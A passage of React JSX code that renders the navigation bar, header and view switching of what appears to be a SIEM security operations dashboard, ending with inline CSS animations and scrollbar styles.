            color: view===n.id ? T.cyan : T.t2,
            padding:"0 18px", height:"100%", cursor:"pointer",
            fontFamily:"monospace", fontSize:9, letterSpacing:2.5,
            display:"flex", alignItems:"center", gap:7,
            transition:"color 0.15s",
          }}>
            <span>{n.icon}</span>{n.label}
          </button>
        ))}

        <div style={{ marginLeft:"auto", display:"flex", alignItems:"center", gap:18 }}>
          <div style={{ display:"flex", alignItems:"center", gap:6, fontSize:8, color:T.green }}>
            <div style={{ width:6, height:6, borderRadius:"50%", background:T.green,
              boxShadow:`0 0 8px ${T.green}`, animation:"pulse 2s ease-in-out infinite" }} />
            ALL SYSTEMS NOMINAL
          </div>
          <div style={{ fontSize:8, color:T.t3, letterSpacing:1 }}>v5.0.0</div>
        </div>
      </nav>

      {/* Main content */}
      <div style={{ position:"relative", zIndex:2, padding:"26px 28px",
        maxWidth:1380, margin:"0 auto" }}>
        {view === "dashboard" && (
          <div>
            <div style={{ marginBottom:22 }}>
              <div style={{ fontSize:8, color:T.t3, letterSpacing:3.5, marginBottom:5 }}>
                SECURITY OPERATIONS CENTER
              </div>
              <h1 style={{ margin:0, fontSize:20, fontWeight:900, color:T.t0, letterSpacing:2 }}>
                SIEM <span style={{ color:T.cyan }}>Live Dashboard</span>
              </h1>
              <p style={{ color:T.t3, fontSize:9, marginTop:5, lineHeight:1.7 }}>
                Real-time alert queue · severity analytics · ATT&CK tactic coverage
              </p>
            </div>
            <Dashboard onOpenCase={openCase} />
          </div>
        )}
        {view === "cases" && <CaseGrid onOpen={openCase} />}
      </div>

      <style>{`
        @keyframes pulse { 0%,100%{opacity:1;box-shadow:0 0 8px #00F08088} 50%{opacity:0.3;box-shadow:none} }
        * { box-sizing:border-box; }
        ::-webkit-scrollbar { width:5px; height:5px; }
        ::-webkit-scrollbar-track { background:#010306; }
        ::-webkit-scrollbar-thumb { background:#163550; }
        ::-webkit-scrollbar-thumb:hover { background:#00C8F040; }
      `}</style>
    </div>
  );
}
